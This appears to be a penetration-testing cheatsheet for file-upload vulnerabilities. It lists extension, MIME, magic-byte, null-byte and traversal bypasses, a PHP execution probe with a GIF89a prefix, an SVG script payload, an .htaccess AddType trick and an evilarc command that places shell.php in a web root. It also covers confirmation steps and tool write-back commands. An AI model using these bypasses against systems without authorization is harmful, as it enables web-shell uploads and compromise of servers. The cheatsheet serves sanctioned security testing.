<!-- Original hiroX cheatsheet. Sources: PayloadsAllTheThings (MIT), Claude-BugHunter (CC BY 4.0). Payload strings preserved; prose original. -->
# File upload payload cheatsheet

## When to use

Every feature that stores a user file: avatars, attachments, imports, invoice and
resume uploaders, archive extractors, and document converters. The bug is not
that bytes were accepted; it is that the stored file is later served, executed,
parsed, or fetched by a component with a different trust level.

## Contexts and signals

| Context | What to try | What proves it |
|---|---|---|
| Extension allowlist | `.php.jpg`, `.phtml`, `.pHp`, `.php5` | Uploaded path runs code |
| MIME check only | `Content-Type: image/jpeg` with a script body | Accepted, then executes |
| Magic byte check | `GIF89a;` prefix before code | Accepted and executes |
| SVG served same origin | `<script>` inside the SVG | Stored XSS fires in a browser |
| Office or ZIP parsing | XXE in an XML part, or `../` entry | Callback or file outside the dir |
| Image processor | ImageMagick or ffmpeg URL fetch | OOB callback or internal read |
| Filename handling | `../`, SQLi, or XSS in the filename | Write outside dir or stored XSS |
| PDF converter | `/URI` or `/GoToR` action | Callback from the converter |

## Canary

Name every test file with a unique stem such as `bf71337` and point every
reached URL at a unique callback path. Use a computed marker in executables so
reflection cannot fake the result, and clean up when allowed.

## Minimal payloads

```text
filename="bf71337.php.jpg"
filename="bf71337.phtml"
Content-Type: image/jpeg
```

```php
GIF89a;<?php printf('bf71337'.(6*7)); ?>
```

```xml
<svg xmlns="http://www.w3.org/2000/svg"><script>alert('bf71337')</script></svg>
```

```text
AddType application/x-httpd-php .rce
```

Archive traversal:
`python3 evilarc.py shell.php -o unix -p "../../../var/www/html/" -d 5 -f bf71337.zip`

## Encoding and bypasses

| Filter | Variant |
|---|---|
| extension allowlist | double extension, reverse double, case, `.phtml/.phar/.pht/.php5` |
| null byte | `%00` in legacy path handling |
| newline and whitespace | `%0d%0a`, `%20`, trailing dots and slashes on Windows |
| MIME and magic bytes | duplicated `Content-Type`, `GIF89a;` or `%PDF-1.4` prefix |
| direct shell blocked | `.htaccess`, `web.config`, `uwsgi.ini` config upload |
| path traversal | `..%2f`, absolute paths, NTFS `::$data` |
| filename display | RTLO `%E2%80%AE`, `filename*=UTF8''` |
| archive extraction | `../` entries and symlink entries |

## Confirmation

Prove the lifecycle: stored, reachable at a known URL, then executed or parsed.
Show the computed marker, the browser alert in a victim context, or the parser
callback. Control: a benign extension must not execute; a missing file must not 200.

## False positives and traps

1. A 200 from upload means accepted, not executed; fetch and test the object.
2. A file on a CDN with no execution or same-origin context is not RCE or XSS.
3. Your literal marker reflected in an error page is not execution.
4. An image library may re-encode and strip the payload; test the output.
5. A UUID rename with no extension makes extension bypasses irrelevant.
6. ZIP slip may write to a directory that is never served; verify the location.

## Write-back

```bash
hx coverage set --class file-upload --shape '<shape>' --identity <identity> \
  --verdict tested|blocked|not_applicable|partial --evidence '<path>' --note '<what died>'
```

A new endpoint goes to `hx op add --method <M> --url '<URL>' --auth <identity>`.
Medium or above: `hx finding add ...` then `hx report new --finding <F-ID>`.
